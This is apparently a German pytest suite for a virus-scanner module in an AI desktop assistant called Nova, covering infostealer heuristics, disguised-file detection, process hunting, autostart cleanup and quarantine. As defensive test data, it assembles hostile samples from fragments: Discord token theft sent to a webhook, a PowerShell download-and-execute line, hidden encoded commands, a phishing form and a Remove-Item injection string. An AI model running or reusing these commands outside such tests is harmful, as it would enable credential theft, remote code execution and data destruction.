"""Virenscanner (assistant/virenscan.py): Faustregeln, Dateigang, Live-Fortschritt, Prozess-Jagd (Baum +
abgespaltene Prozesse), Autostart-Reste, Quarantaene und die Zentrale. Nichts hier beruehrt den echten PC:
PowerShell, Defender, Prozesse und Netz sind Fakes.

WICHTIG: Verdaechtige Beispiel-Texte werden zur Laufzeit aus Bruchstuecken zusammengesetzt (_s). Diese Datei liegt
im Repo auf dem Desktop - stuende ein Infostealer-Muster hier am Stueck, wuerde Novas eigener Schnellscan sie als
Fund melden. test_diese_datei_loest_keinen_fund_aus prueft genau das.
"""
from __future__ import annotations

import json
import threading
import time
from pathlib import Path

import pytest

from assistant import sicherheit as S
from assistant import virenscan as V
from tests._pe_bau import mini_pe


def _s(*teile: str) -> str:
    return "".join(teile)


DISCORD = _s("C:\\Users\\u\\AppData\\Roaming\\disc", "ord\\Local Storage\\level", "db")
BROWSER = _s("Google\\Chr", "ome\\User Data\\Default\\Log", "in Data")
WALLET = _s("wallet", ".dat")
WEBHOOK = _s("https://disc", "ord.com/api/web", "hooks/123/abc")
VERSCHL = _s("-en", "c ") + "QQBCAEMARABFAEYARwBIAEkASgBLAEwATQBOAE8AUAA="
VERSTECKT = _s("-w hid", "den")
NACHLADEN = _s("I", "EX (New-Object Net.Web", "Client).Download", "String('http://x')")
LADEN = _s("Invoke-Web", "Request https://example.org/tool.zip -OutFile tool.zip")
BYPASS = _s("-Execution", "Policy Byp", "ass")

ORTE = S.Orte(windows="c:\\windows", benutzer="c:\\users\\u", temp=["c:\\users\\u\\appdata\\local\\temp"],
              beschreibbar=["c:\\users\\u", "c:\\programdata", "c:\\users\\u\\appdata\\local\\temp"],
              downloads="c:\\users\\u\\downloads")


# ================================================================ Inhalts-Faustregeln
def test_infostealer_lesen_plus_versand_ist_hoch():
    stufe, gruende = V.inhalt_pruefen("x.py", f"p = r'{DISCORD}'\nrequests.post('{WEBHOOK}', data=tok)")
    assert stufe == "hoch" and "Infostealer-Muster" in gruende[0] and "Discord-Webhook" in gruende[0]


def test_anmeldespeicher_ohne_versand_ist_schwaecher():
    assert V.inhalt_pruefen("x.py", f"{DISCORD}\n{BROWSER}")[0] == "mittel"     # mehrere Speicher
    assert V.inhalt_pruefen("x.js", f"open('{WALLET}')")[0] == "niedrig"        # einer (z.B. echte Wallet-App)


def test_nachlade_tricks_stark_und_schwach():
    assert V.inhalt_pruefen("a.ps1", f"powershell {VERSTECKT} {VERSCHL}")[0] == "hoch"
    assert V.inhalt_pruefen("a.ps1", f"{NACHLADEN}")[0] == "mittel"
    # Ganz normales Entwickler-/Installationsskript: nur ein Hinweis, kein Alarm.
    assert V.inhalt_pruefen("setup.ps1", f"{LADEN}\n{BYPASS}")[0] == "niedrig"
    alle = {t for _m, t in S._GEFAEHRLICHE_BEFEHLE}
    assert V.SCHWACHE_BEFEHLE <= alle                     # Texte in sicherheit.py nicht still umbenannt


def test_phishing_seite_nur_wo_sie_ankommt():
    seite = ('<form action="https://login-check.example/p"><input name="u">'
             '<input type="password" name="p"></form>')
    assert V.inhalt_pruefen("konto.html", seite)[0] == "mittel"
    assert V.inhalt_pruefen("konto.html", seite, web=False)[0] is None      # Anmeldeseite einer App
    assert V.inhalt_pruefen("bild.svg", "<svg><script>alert(1)</script></svg>")[0] == "mittel"
    assert V.inhalt_pruefen("x.url", "[InternetShortcut]\nURL=file://10.0.0.5/share/a")[0] == "mittel"
    assert V.inhalt_pruefen("x.html", "<p>Hallo</p>") == (None, [])


def test_datei_bewerten_fingerabdruck_tarnung_und_regeln():
    sha = "a" * 64
    b = V.datei_bewerten("c:\\users\\u\\downloads\\tool.exe", ORTE, sha256=sha, hashliste={sha})
    assert b.stufe == "hoch" and b.bestaetigt and "MalwareBazaar" in b.quelle
    b = V.datei_bewerten("c:\\users\\u\\downloads\\rechnung.pdf", ORTE, kopf=b"MZ\x90\x00")
    assert b.stufe == "hoch" and "beginnt mit \u201eMZ\u201c" in b.gruende[0] and "%PDF" in b.gruende[0]
    assert b.regeln == ["tarnung_endung"]
    assert V.datei_bewerten("c:\\users\\u\\downloads\\setup.tmp", ORTE, kopf=b"MZ") is None   # .tmp ist oft echt
    b = V.datei_bewerten("c:\\users\\u\\downloads\\rechnung.pdf.exe", ORTE)
    assert b.stufe == "hoch" and "du siehst \u201erechnung.pdf\u201c" in b.gruende[0] and "(.exe)" in b.gruende[0]
    assert V.datei_bewerten("c:\\users\\u\\downloads\\rechnung.pdf.exe", ORTE, regeln=False) is None
    assert V.datei_bewerten("c:\\users\\u\\appdata\\x\\a7f3c9e1b2d4.dll", ORTE) is None   # nur "Zufallsname"


def test_empfehlungen():
    def b(**kw):
        return V.Befund(id="x", art=kw.pop("art", "datei"), stufe=kw.pop("stufe", "hoch"), titel="t", **kw)

    assert V.empfehlung(b(pfad="c:\\users\\u\\a.exe", bestaetigt=True), ORTE)[0] == "loeschen"
    assert V.empfehlung(b(pfad="c:\\users\\u\\a.exe"), ORTE)[0] == "quarantaene"
    assert V.empfehlung(b(pfad="c:\\users\\u\\a.exe", stufe="niedrig"), ORTE)[0] == "pruefen"
    assert V.empfehlung(b(pfad="c:\\windows\\system32\\x.dll", bestaetigt=True), ORTE)[0] == "defender"
    assert V.empfehlung(b(pfad="c:\\windows\\temp\\x.exe"), ORTE)[0] == "quarantaene"      # Windows\Temp schon
    assert V.empfehlung(b(art="virenschutz"), ORTE)[0] == "beheben"
    assert V.empfehlung(b(art="erweiterung", pfad="ext"), ORTE)[0] == "erweiterung"


def test_diese_datei_loest_keinen_fund_aus():
    quelle = Path(__file__).read_text(encoding="utf-8")
    assert V.inhalt_pruefen("test_virenscan.py", quelle)[0] is None


# ================================================================ Dateien finden + lesen
def _baum(tmp_path: Path) -> Path:
    for rel, inhalt in {"a.exe": b"MZ", "b.txt": b"hallo", "sub/c.ps1": b"echo", "sub/tief/d.js": b"x",
                        "node_modules/e.js": b"x", "privat/f.exe": b"MZ"}.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(inhalt)
    return tmp_path


def test_dateien_finden_regeln(tmp_path):
    w = _baum(tmp_path)
    namen = lambda it: sorted(p.name for p, _ in it)  # noqa: E731
    assert namen(V.dateien_finden([V.Ziel(w, 5, True)])) == ["a.exe", "b.txt", "c.ps1", "d.js", "f.exe"]
    assert namen(V.dateien_finden([V.Ziel(w, 5, False)])) == ["a.exe", "c.ps1", "d.js", "f.exe"]   # nur Endungen
    assert namen(V.dateien_finden([V.Ziel(w, 1, True)])) == ["a.exe", "b.txt", "c.ps1", "f.exe"]   # Tiefe
    assert namen(V.dateien_finden([V.Ziel(w, 5, True), V.Ziel(w / "sub", 5, True)])) == \
        ["a.exe", "b.txt", "c.ps1", "d.js", "f.exe"]                                                   # keine Doppelten
    assert "f.exe" not in namen(V.dateien_finden([V.Ziel(w, 5, True)], ausnahmen=(w / "privat",)))
    assert namen(V.dateien_finden([V.Ziel(w, 5, True)], ausnahmen=(w,), erlaubt=(w / "sub",))) == ["c.ps1", "d.js"]
    assert len(list(V.dateien_finden([V.Ziel(w, 5, True)], max_dateien=2))) == 2
    assert list(V.dateien_finden([V.Ziel(w, 5, True)], abbrechen=lambda: True)) == []


def test_datei_lesen(tmp_path, monkeypatch):
    p = tmp_path / "x.ps1"
    p.write_bytes(b"echo hallo")
    sha, kopf, text = V.datei_lesen(p, text_lesen=True)
    assert len(sha) == 64 and kopf.startswith(b"echo") and "hallo" in text
    lnk = tmp_path / "y.lnk"
    lnk.write_bytes(_s("C:\\boese\\a.exe ", VERSTECKT).encode("utf-16-le"))
    assert "C:\\boese\\a.exe" in V.datei_lesen(lnk, text_lesen=True)[2]           # UTF-16 in Verknuepfungen
    monkeypatch.setattr(V, "MAX_HASH_BYTES", 4)
    sha, kopf, _ = V.datei_lesen(p, text_lesen=False)
    assert sha == "" and kopf.startswith(b"echo")                                  # zu gross: ohne Fingerabdruck


# ================================================================ Scan-Job (Live)
def _proben(ordner: Path) -> Path:
    ordner.mkdir(parents=True, exist_ok=True)
    (ordner / "rechnung.pdf").write_bytes(mini_pe())     # echtes (winziges) Programm mit PDF-Endung
    (ordner / "nimm.py").write_text(f"p = r'{DISCORD}'\npost('{WEBHOOK}')", encoding="utf-8")
    (ordner / "notizen.txt").write_text("ganz normal", encoding="utf-8")
    for i in range(30):
        (ordner / f"bild{i}.png").write_bytes(b"\x89PNG....")
    return ordner


def test_scan_job_live_fortschritt_und_funde(tmp_path):
    ordner = _proben(tmp_path / "scan")
    meldungen, funde = [], []
    geprueft = []

    def defender(pfad):
        geprueft.append(Path(pfad).name)
        return (True, "Trojan:Win32/Test") if pfad.endswith("rechnung.pdf") else (False, "")

    job = V.ScanJob("ordner", str(ordner), orte=ORTE, melden=meldungen.append, fund_melden=funde.append,
                    defender=defender, system=None)
    job.lauf()
    z = job.zustand()
    assert z["phase"] == "fertig" and not z["laeuft"] and z["prozent"] == 100.0 and z["gesamt"] == 33
    phasen = [m["phase"] for m in meldungen]
    assert phasen.index("zaehlen") < phasen.index("dateien") < phasen.index("gegenprobe") < phasen.index("fertig")
    namen = {b.titel: b for b in job.befunde}
    assert set(namen) == {"rechnung.pdf", "nimm.py"}
    assert namen["rechnung.pdf"].bestaetigt and namen["rechnung.pdf"].empfehlung == "loeschen"
    assert "Windows Defender erkennt" in namen["rechnung.pdf"].gruende[0]
    assert namen["nimm.py"].stufe == "hoch" and not namen["nimm.py"].bestaetigt
    assert "Windows Defender: nichts gefunden" in namen["nimm.py"].gruende[-1]
    assert namen["nimm.py"].empfehlung == "quarantaene"
    assert sorted(geprueft) == ["nimm.py", "rechnung.pdf"]
    assert {f.titel for f in funde} >= {"rechnung.pdf", "nimm.py"}                 # live gemeldet


def test_nova_quellcode_meldet_sich_nicht_selbst(tmp_path):
    # Ein Nova-Checkout (z.B. das Repo auf dem Desktop): die Regeln darin enthalten die Suchwoerter selbst.
    repo = tmp_path / "nova-git"
    (repo / "assistant").mkdir(parents=True)
    (repo / "assistant" / "virenscan.py").write_text("# regeln", encoding="utf-8")
    (repo / "assistant" / "sicherheit.py").write_text("# regeln", encoding="utf-8")
    regeln = f"MUSTER = r'{DISCORD}|{WEBHOOK}'"
    (repo / "assistant" / "regeln.py").write_text(regeln, encoding="utf-8")
    (repo / "tarnung.pdf").write_bytes(b"MZ" + b"\x00" * 50)        # Tarnung wird trotzdem erkannt
    fremd = tmp_path / "fremd"
    fremd.mkdir()
    (fremd / "regeln.py").write_text(regeln, encoding="utf-8")
    job = V.ScanJob("schnell", ziele=[V.Ziel(tmp_path, 5, True)], orte=ORTE, defender=None, system=None)
    job.lauf()
    gefunden = {Path(b.pfad).relative_to(tmp_path).as_posix() for b in job.befunde}
    assert gefunden == {"nova-git/tarnung.pdf", "fremd/regeln.py"}


def test_scan_job_ignoriert_abbrechen_und_system(tmp_path):
    ordner = _proben(tmp_path / "scan")
    vorher = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None)
    vorher.lauf()
    ign = {b.id for b in vorher.befunde if b.titel == "nimm.py"}
    job = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None, ignoriert=ign)
    job.lauf()
    assert [b.titel for b in job.befunde] == ["rechnung.pdf"]
    stop = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None)
    stop.abbrechen()
    stop.lauf()
    assert stop.zustand()["phase"] == "abgebrochen"
    sys_fund = V.Befund(id="s1", art="autostart", stufe="mittel", titel="Autostart: x", pfad="c:\\users\\u\\x.exe")
    mit = V.ScanJob("schnell", ziele=[V.Ziel(ordner, 1, True)], orte=ORTE, defender=None, system=lambda: [sys_fund])
    mit.lauf()
    assert any(b.id == "s1" for b in mit.befunde)


def test_aus_fund_uebernimmt_defender_funde_als_bestaetigt():
    f = S.Fund("hoch", "Virenschutz", "Defender-Fund: Trojan:Win32/X", pfad="c:\\users\\u\\a.exe", gruende=["g"])
    b = V.aus_fund(f)
    assert b.art == "virenschutz" and b.bestaetigt and b.quelle == "Windows Defender"
    assert V.empfehlung(b, ORTE)[0] == "loeschen"
    assert V.aus_fund(S.Fund("mittel", "Browser", "Erweiterung X")).art == "erweiterung"


# ================================================================ Malware-Datenbank
def test_hashliste_aktualisieren(tmp_path):
    h1, h2 = "1" * 64, "2" * 64
    r = V.hashliste_aktualisieren(tmp_path, holen=lambda url: f"# kommentar\n{h1}\n{h2}\n")
    assert r == {"ok": True, "neu": 2, "anzahl": 2} and V.hashliste_laden(tmp_path) == {h1, h2}
    r = V.hashliste_aktualisieren(tmp_path, holen=lambda url: f"{h2}\n{'3' * 64}\n")
    assert r["neu"] == 1 and r["anzahl"] == 3 and V.hashliste_info(tmp_path)["anzahl"] == 3

    def kaputt(url):
        raise OSError("kein Netz")

    assert not V.hashliste_aktualisieren(tmp_path, holen=kaputt)["ok"]
    assert V.hashliste_laden(tmp_path) == {h1, h2, "3" * 64}                       # alte Liste bleibt


# ================================================================ Prozess-Jagd
ZIEL = "c:\\users\\u\\appdata\\roaming\\xyz\\malware.exe"


def _p(pid, eltern, name, pfad="", befehl="", start=10.0):
    return {"pid": pid, "eltern": eltern, "name": name, "pfad": pfad, "befehl": befehl, "start": start}


SNAP = [
    _p(50, 1, "explorer.exe", "c:\\windows\\explorer.exe", start=1),
    _p(100, 50, "malware.exe", ZIEL, start=10),
    _p(101, 100, "cmd.exe", "c:\\windows\\system32\\cmd.exe", start=11),                 # Unterprozess
    _p(102, 101, "conhost.exe", "c:\\windows\\system32\\conhost.exe", start=12),          # Enkel
    _p(200, 50, "rundll32.exe", "c:\\windows\\system32\\rundll32.exe",
       befehl=f'rundll32.exe "{ZIEL}",Start', start=20),                                   # Wirtsprozess
    _p(300, 999, "watchdog.exe", "c:\\users\\u\\appdata\\roaming\\xyz\\watchdog.exe", start=15),   # abgespalten
    _p(301, 300, "helfer.exe", "c:\\users\\u\\appdata\\roaming\\xyz\\helfer.exe", start=16),       # dessen Kind
    _p(310, 998, "anderes.exe", "c:\\users\\u\\downloads\\anderes.exe", start=15),        # verwaist, fremder Ordner
    _p(400, 100, "alt.exe", "c:\\program files\\x\\alt.exe", start=5),                   # PID-Wiederverwendung
    _p(500, 100, "svchost.exe", "c:\\windows\\system32\\svchost.exe", start=11),         # kritisch: nie
    _p(600, 50, "ki-app.exe", "c:\\users\\u\\nova\\ki-app.exe", befehl=f"ki-app.exe --scan {ZIEL}", start=3),
    _p(700, 50, "kopie.exe", "c:\\users\\u\\appdata\\local\\temp\\kopie.exe", start=30),  # gleicher Fingerabdruck
]


def test_ziele_finden_baum_wirt_kopie_und_abgespaltene():
    ziele = V.ziele_finden(SNAP, ZIEL, sha256="abc", hash_fn=lambda p: "abc" if p.endswith("kopie.exe") else "x",
                           eigene_pids={600}, orte=ORTE)
    assert ziele[100] == "laeuft direkt aus der Datei"
    assert "Unterprozess" in ziele[101] and "Unterprozess" in ziele[102]
    assert "Befehlszeile" in ziele[200]
    assert "abgespaltener Prozess" in ziele[300] and "Unterprozess" in ziele[301]
    assert "gleicher Fingerabdruck" in ziele[700]
    for nie in (50, 310, 400, 500, 600):
        assert nie not in ziele, nie


def test_in_gemeinsamem_ordner_keine_vermutungen_ueber_verwaiste():
    ziel = "c:\\users\\u\\downloads\\malware.exe"
    snap = [_p(100, 50, "malware.exe", ziel), _p(300, 999, "installer.exe", "c:\\users\\u\\downloads\\installer.exe")]
    assert set(V.ziele_finden(snap, ziel, orte=ORTE)) == {100}


def test_eigene_prozesse_mit_vorfahren():
    snap = [_p(10, 4, "python.exe"), _p(20, 10, "ki-app.exe"), _p(30, 20, "nova.exe")]
    assert V.eigene_prozesse(snap, ich=30) == {30, 20, 10}


def test_prozesse_jagen_erst_einfrieren_dann_beenden_und_neustarts():
    runden = [[_p(100, 50, "malware.exe", ZIEL), _p(101, 100, "kind.exe", start=11)],
              [_p(105, 50, "malware.exe", ZIEL, start=40)],             # hat sich neu gestartet
              []]
    protokoll = []
    bericht = V.prozesse_jagen(ZIEL, snapshot_fn=lambda: runden.pop(0) if runden else [],
                               einfrieren=lambda pid: protokoll.append(("frieren", pid)) or True,
                               beenden=lambda pid: protokoll.append(("beenden", pid)) or True,
                               warten=lambda s: None, orte=ORTE, ich=1)
    assert protokoll[:4] == [("frieren", 100), ("frieren", 101), ("beenden", 100), ("beenden", 101)]
    assert [(b["pid"], b["runde"]) for b in bericht] == [(100, 1), (101, 1), (105, 2)]
    assert all(b["beendet"] for b in bericht)


# ================================================================ Autostart-Reste
def test_persistenz_treffer_alle_arten(monkeypatch):
    monkeypatch.setenv("APPDATA", "C:\\Users\\u\\AppData\\Roaming")
    eintraege = [
        {"art": "registry", "schluessel": "HKCU:\\...\\Run", "name": "upd", "befehl": f'"{ZIEL}" -silent'},
        {"art": "ordner", "datei": "C:\\...\\Startup\\x.lnk", "name": "x.lnk", "befehl": f'"{ZIEL}"'},
        {"art": "aufgabe", "pfad": "\\", "name": "Sync", "befehl": "%APPDATA%\\xyz\\malware.exe /run"},
        {"art": "dienst", "name": "svcx", "befehl": f"C:\\Windows\\System32\\rundll32.exe {ZIEL},Main"},
        {"art": "registry", "schluessel": "HKCU:\\...\\Run", "name": "OneDrive", "befehl": "C:\\Programme\\od.exe"},
    ]
    treffer = V.persistenz_treffer(eintraege, ZIEL)
    assert [t["name"] for t in treffer] == ["upd", "x.lnk", "Sync", "svcx"]


def test_persistenz_entfernen_schleust_keine_befehle_ein(monkeypatch):
    monkeypatch.setattr(V.sys, "platform", "win32")
    gesehen = {}

    def ps(skript, env, timeout):
        gesehen["skript"], gesehen["env"] = skript, env
        return json.dumps([{"art": "aufgabe", "name": "x", "ok": True, "fehler": ""}])

    boese = "x'; Remove-Item C:\\ -Recurse; '"
    V.persistenz_entfernen([{"art": "aufgabe", "pfad": "\\", "name": boese}], ps=ps)
    assert boese not in gesehen["skript"] and boese in json.loads(gesehen["env"]["NOVA_EINTRAEGE"])[0]["name"]


def test_autostarts_aufraeumen_verbindet_eintrag_und_ergebnis():
    eintrag = {"art": "registry", "schluessel": "HKCU:\\Run", "name": "upd", "befehl": ZIEL}
    raus = V.autostarts_aufraeumen(ZIEL, sammeln=lambda: [eintrag],
                                   entfernen=lambda t: [{"ok": False, "fehler": "Zugriff verweigert"}])
    assert raus == [{**eintrag, "ok": False, "fehler": "Zugriff verweigert"}]


# ================================================================ Quarantaene
def _schad(tmp_path: Path) -> tuple[Path, V.Befund]:
    p = tmp_path / "user" / "xyz" / "malware.exe"
    p.parent.mkdir(parents=True)
    p.write_bytes(b"MZ" + bytes(range(256)) * 10)
    b = V.Befund(id="0123456789ab", art="datei", stufe="hoch", titel="malware.exe", pfad=str(p),
                 sha256=V.sha256_datei(str(p)))
    return p, b


def test_quarantaene_und_wiederherstellen(tmp_path):
    p, b = _schad(tmp_path)
    original = p.read_bytes()
    root = tmp_path / "nova"
    jagd, reste = [], []
    r = V.behandeln(root, b, endgueltig=False, orte=ORTE,
                    jagen=lambda ziel, sha: jagd.append((ziel, sha)) or [{"pid": 1, "beendet": True}],
                    aufraeumen=lambda ziel: reste.append(ziel) or [{"art": "registry", "ok": True}])
    assert r["ok"] and not p.exists() and jagd == [(str(p), b.sha256)] and reste == [str(p)]
    assert "1 von 1 Prozess(en) beendet" in r["text"]
    liste = V.quarantaene_liste(root)
    assert [q["name"] for q in liste] == ["malware.exe"]
    blob = (root / "data" / "virenscan" / "quarantaene" / r["qid"] / "inhalt.bin").read_bytes()
    assert blob != original and b"MZ" not in blob[:2]                    # laeuft nicht mehr, wird nicht erkannt
    w = V.wiederherstellen(root, r["qid"])
    assert w["ok"] and p.read_bytes() == original and V.quarantaene_liste(root) == []


def test_sofort_loeschen_und_endgueltig(tmp_path):
    p, b = _schad(tmp_path)
    root = tmp_path / "nova"
    r = V.behandeln(root, b, endgueltig=True, orte=ORTE, jagen=lambda z, s: [], aufraeumen=lambda z: [])
    assert r["ok"] and not p.exists() and V.quarantaene_liste(root) == []
    p2, b2 = _schad(tmp_path / "zwei")
    r2 = V.behandeln(root, b2, endgueltig=False, orte=ORTE, jagen=lambda z, s: [], aufraeumen=lambda z: [])
    assert V.endgueltig_loeschen(root, r2["qid"])["ok"] and V.quarantaene_liste(root) == []


def test_sperren_beim_behandeln(tmp_path):
    root = tmp_path / "nova"
    weg = V.Befund(id="0123456789ab", art="datei", stufe="hoch", titel="x", pfad=str(tmp_path / "fehlt.exe"))
    assert "gibt es nicht" in V.behandeln(root, weg, endgueltig=True, orte=ORTE)["error"]
    p, b = _schad(tmp_path)
    eigen = V.behandeln(root, b, endgueltig=True, orte=ORTE, eigene=(str(p.parent),))
    assert "Nova selbst" in eigen["error"] and p.exists()
    p.write_bytes(b"veraendert")
    assert "geaendert" in V.behandeln(root, b, endgueltig=True, orte=ORTE)["error"] and p.exists()
    assert "Windows-Ordner" in V.sperre("c:\\windows\\system32\\kernel32.dll", ORTE) or \
        "gibt es nicht" in V.sperre("c:\\windows\\system32\\kernel32.dll", ORTE)
    assert not V.wiederherstellen(root, "../../etc")["ok"]                        # kein Pfad-Trick


# ================================================================ Zentrale
def _scanner(tmp_path, **kw):
    ordner = _proben(tmp_path / "scan")
    ereignisse = []
    fabrik = lambda umfang, o, **k: V.ScanJob(umfang, o, orte=ORTE, defender=None, system=None, **k)  # noqa: E731
    kw.setdefault("defender_update", lambda: "Defender (Test) aktualisiert")   # nie das echte MpCmdRun
    vs = V.Virenscanner(tmp_path / "nova", ereignisse.append, job_fabrik=fabrik, **kw)
    return vs, ordner, ereignisse


def _warten(vs):
    ende = time.monotonic() + 10
    while vs.zustand()["laeuft"] and time.monotonic() < ende:
        time.sleep(0.02)


def test_zentrale_scan_ereignisse_und_aktionen(tmp_path):
    behandelt = []

    def behandeln_fake(root, b, *, endgueltig, eigene):
        behandelt.append((b.titel, endgueltig))
        return {"ok": True, "text": f"{b.titel} erledigt"}

    vs, ordner, ereignisse = _scanner(tmp_path, behandeln_fn=behandeln_fake)
    assert not vs.starten("ordner", str(tmp_path / "gibtsnicht"))["ok"]
    vs.starten("ordner", str(ordner))
    _warten(vs)
    z = vs.zustand()
    titel = {b["titel"]: b for b in z["befunde"]}
    assert set(titel) == {"rechnung.pdf", "nimm.py"} and z["fortschritt"]["phase"] == "fertig"
    assert any(e["type"] == "virenscan_fund" for e in ereignisse) and any(e["type"] == "virenscan" for e in ereignisse)
    r = vs.aktion("quarantaene", titel["nimm.py"]["id"])
    assert r["ok"] and behandelt == [("nimm.py", False)]
    assert {b["titel"]: b["status"] for b in r["zustand"]["befunde"]}["nimm.py"] == "quarantaene"
    vs.aktion("ignorieren", titel["rechnung.pdf"]["id"])
    assert [b["titel"] for b in vs.zustand()["befunde"]] == ["nimm.py"]
    vs2 = V.Virenscanner(tmp_path / "nova", lambda e: None)
    assert titel["rechnung.pdf"]["id"] in vs2.ignoriert                            # bleibt gemerkt
    assert not vs.aktion("loeschen", "gibtsnicht")["ok"]


def test_dauer_steht_nach_dem_ende_still(tmp_path):
    uhr = [100.0]
    job = V.ScanJob("ordner", str(_proben(tmp_path / "scan")), orte=ORTE, defender=None, system=None,
                    uhr=lambda: uhr[0])
    uhr[0] = 107.0
    job.lauf()
    uhr[0] = 500.0                                     # viel spaeter: die angezeigte Dauer bleibt 7 s
    assert job.zustand()["dauer"] == 7.0


def test_karte_folgt_wiederherstellen_und_endgueltig(tmp_path):
    import functools

    behandeln = functools.partial(V.behandeln, orte=ORTE, jagen=lambda z, s: [], aufraeumen=lambda z: [])
    vs, ordner, _ = _scanner(tmp_path, behandeln_fn=behandeln)
    vs.starten("ordner", str(ordner))
    _warten(vs)
    fid = next(b["id"] for b in vs.zustand()["befunde"] if b["titel"] == "rechnung.pdf")
    assert vs.aktion("quarantaene", fid)["ok"] and not (ordner / "rechnung.pdf").exists()
    qid = vs.zustand()["quarantaene"][0]["id"]
    r = vs.aktion("wiederherstellen", qid)
    karte = next(b for b in r["zustand"]["befunde"] if b["id"] == fid)
    assert (ordner / "rechnung.pdf").exists() and karte["status"] == "wiederhergestellt"
    vs.befunde[fid].status = "offen"                      # erneut wegsperren, dann endgueltig loeschen
    vs.aktion("quarantaene", fid)
    r = vs.aktion("endgueltig", vs.zustand()["quarantaene"][0]["id"])
    assert next(b for b in r["zustand"]["befunde"] if b["id"] == fid)["status"] == "entfernt"


# ================================================================ App: Routen, /scan
@pytest.fixture
def server(tmp_path, monkeypatch):
    from assistant.app.controller import AppController
    from assistant.app.server import AppServer
    from assistant.config import load_config

    monkeypatch.setattr(V, "defender_pruefen", lambda pfad, *a, **k: (None, ""))   # nie das echte Defender
    monkeypatch.setattr(V, "system_pruefen", lambda: [])                           # nie echtes PowerShell
    cfg = load_config(tmp_path / "nova")
    cfg.update.modus = "aus"
    cfg.anthropic_api_key = cfg.anthropic_api_key or "sk-ant-test-schluessel"
    cfg.provider.aktiv = "claude"
    srv = AppServer(lambda broadcast: AppController(cfg, broadcast))
    srv.start()
    srv.events = srv.hub.subscribe()
    try:
        yield srv
    finally:
        vs = srv.controller.__dict__.get("_virenscan")
        if vs is not None and vs.job is not None:
            vs.job.abbrechen()
        srv.controller.shutdown()
        srv.stop()


def _api(srv, body=None):
    import urllib.request

    req = urllib.request.Request(f"http://127.0.0.1:{srv.port}/api/virenscan",
                                 data=json.dumps(body).encode() if body is not None else None,
                                 headers={"X-KI-Token": srv.token, "Content-Type": "application/json"},
                                 method="POST" if body is not None else "GET")
    with urllib.request.urlopen(req, timeout=10) as r:
        return json.loads(r.read())


def _bis_fertig(srv):
    ende = time.monotonic() + 15
    while time.monotonic() < ende:
        z = _api(srv)
        if z["fortschritt"] and not z["laeuft"]:
            return z
        time.sleep(0.05)
    raise AssertionError("Scan wurde nicht fertig")


def test_route_ordner_scan_ueber_die_app(server, tmp_path):
    z = _api(server)
    assert z["ok"] and z["befunde"] == [] and "datenbank" in z and z["fortschritt"] is None
    assert not _api(server, {"aktion": "start", "umfang": "ordner", "ordner": str(tmp_path / "fehlt")})["ok"]
    ordner = _proben(tmp_path / "proben")
    assert _api(server, {"aktion": "start", "umfang": "ordner", "ordner": str(ordner)})["ok"]
    z = _bis_fertig(server)
    assert {b["titel"] for b in z["befunde"]} == {"rechnung.pdf", "nimm.py"}
    assert all(b["empfehlung_text"] for b in z["befunde"])
    ign = next(b["id"] for b in z["befunde"] if b["titel"] == "nimm.py")
    assert [b["titel"] for b in _api(server, {"aktion": "ignorieren", "id": ign})["zustand"]["befunde"]] == ["rechnung.pdf"]
    assert not _api(server, {"aktion": "quatsch"})["ok"]


def test_scan_befehl_oeffnet_den_reiter_und_startet(server, tmp_path, monkeypatch):
    ordner = _proben(tmp_path / "proben")
    monkeypatch.setattr(V, "scan_ziele", lambda umfang, o="": [V.Ziel(ordner, 2, True)])   # nie die echten Ordner
    server.controller._scan_command("")
    z = _bis_fertig(server)
    assert z["fortschritt"]["umfang"] == "schnell" and {b["titel"] for b in z["befunde"]} == {"rechnung.pdf", "nimm.py"}
    gesehen = []
    while not server.events.empty():
        gesehen.append(json.loads(server.events.get_nowait()))
    assert any(e.get("type") == "open" and e.get("werkzeug") == "virenscan" for e in gesehen)
    assert any(e.get("type") == "virenscan_fund" for e in gesehen)


def test_zentrale_texte_und_datenbank(tmp_path):
    vs, ordner, ereignisse = _scanner(tmp_path, text=str.upper, holen=lambda url: "f" * 64)
    vs.starten("ordner", str(ordner))
    _warten(vs)
    assert all(b["titel"] == b["titel"].upper() for b in vs.zustand()["befunde"])
    assert vs.datenbank_aktualisieren()["ok"]
    ende = time.monotonic() + 5
    while vs._db_laeuft and time.monotonic() < ende:
        time.sleep(0.02)
    assert vs.zustand()["datenbank"]["anzahl"] == 1 and "Malware-Datenbank: 1 neue" in vs._db_meldung
    assert "Defender (Test) aktualisiert" in vs._db_meldung


def test_datei_pruefen_auf_der_karte_nur_lesend_und_live(tmp_path):
    geprueft = []
    freigabe = threading.Event()

    def pruefen_fake(pfad):
        geprueft.append(pfad)
        freigabe.wait(5)
        return "Windows Defender: nichts gefunden.\nSHA256: abc"

    vs, ordner, ereignisse = _scanner(tmp_path, pruefen_fn=pruefen_fake)
    vs.starten("ordner", str(ordner))
    _warten(vs)
    fund = {b["titel"]: b for b in vs.zustand()["befunde"]}["nimm.py"]
    r = vs.aktion("pruefen", fund["id"])
    assert r["ok"] and "pruefe" in r["text"]
    assert not vs.aktion("pruefen", fund["id"])["ok"]                     # laeuft schon - kein Doppelstart
    assert ereignisse[-1]["type"] == "virenscan_fund" and ereignisse[-1]["fund"]["prueft"] is True
    freigabe.set()
    ende = time.monotonic() + 5
    while time.monotonic() < ende and not vs.befunde[fund["id"]].pruefung:
        time.sleep(0.02)
    karte = ereignisse[-1]["fund"]
    assert karte["prueft"] is False and "nichts gefunden" in karte["pruefung"]
    assert geprueft == [fund["pfad"]] and karte["status"] == "offen"     # nur gelesen, nichts behandelt
    assert Path(fund["pfad"]).exists()


def test_datei_pruefen_ohne_datei_gibt_klare_meldung(tmp_path):
    vs, _ordner, _ = _scanner(tmp_path, pruefen_fn=lambda p: "x")
    b = V.Befund(id="h1", art="hosts", stufe="niedrig", titel="hosts-Eintrag")
    vs.befunde[b.id] = b
    r = vs.aktion("pruefen", "h1")
    assert not r["ok"] and "keine Datei" in r["error"]


def test_signatur_text_verstaendlich_und_herstellername_bleibt():
    assert "nicht pruefbar" in S._signatur_text({"status": "UnknownError"})
    assert S._signatur_text({"status": "Valid", "signer": "Microsoft Corporation"}).endswith("Microsoft Corporation")


# ================================================================ Weniger Fehlalarme, Belege, Zusammenfassen (2.80)
def test_tarnwoerter_nur_als_ganze_wortteile():
    assert S.tarn_wort("Crack_v2.exe") == "Crack"
